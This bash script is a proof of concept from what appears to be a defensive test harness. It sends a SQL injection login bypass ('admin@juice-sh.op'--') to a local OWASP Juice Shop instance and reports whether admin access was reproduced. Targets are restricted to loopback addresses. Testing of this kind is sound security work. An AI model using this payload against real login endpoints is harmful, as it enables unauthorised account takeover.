#!/usr/bin/env bash
# Blue case owasp-010: single-target PoC variant "admin_comment_out".
# Log in as the admin e-mail with the password check commented out.
#
# Usage: admin_comment_out.sh BASE_URL
# Attacks ONE already-running build once and prints exactly one line on stdout:
#   reproduced (exit 0) | not_reproduced (exit 1) | inconclusive (exit 2)
# Diagnostics go to stderr. Benign PoC only; loopback targets only
# (docs/RULES_OF_ENGAGEMENT.md).
set -uo pipefail
verdict() {
  case "$1" in
    reproduced) echo reproduced; exit 0 ;;
    not_reproduced) echo not_reproduced; exit 1 ;;
    *) echo inconclusive; exit 2 ;;
  esac
}
LOOPBACK_RE='^http://(127\.0\.0\.1|localhost|\[::1\]):[0-9]{1,5}/?$'
BASE="${1:-}"
if ! [[ "$BASE" =~ $LOOPBACK_RE ]]; then
  echo "variant: BASE_URL must be a loopback base URL, e.g. http://127.0.0.1:4001" >&2
  verdict inconclusive
fi
BASE="${BASE%/}"
Q="'"
# Any HTTP response (whatever the status) means the service is reachable.
up() { curl -s -o /dev/null --max-time 5 "$BASE/"; }
req() { curl -s --max-time 10 "$@"; }
up || verdict inconclusive
PAYLOAD="{\"email\":\"admin@juice-sh.op${Q}--\",\"password\":\"x\"}"
ATTACK=$(req -X POST "$BASE/rest/user/login" -H 'Content-Type: application/json' -d "$PAYLOAD") || verdict inconclusive
echo "$ATTACK" | grep -q '"umail":"admin@juice-sh.op"' && verdict reproduced
# No side effect: blocked only if the service is still reachable (not crashed).
up || verdict inconclusive
verdict not_reproduced
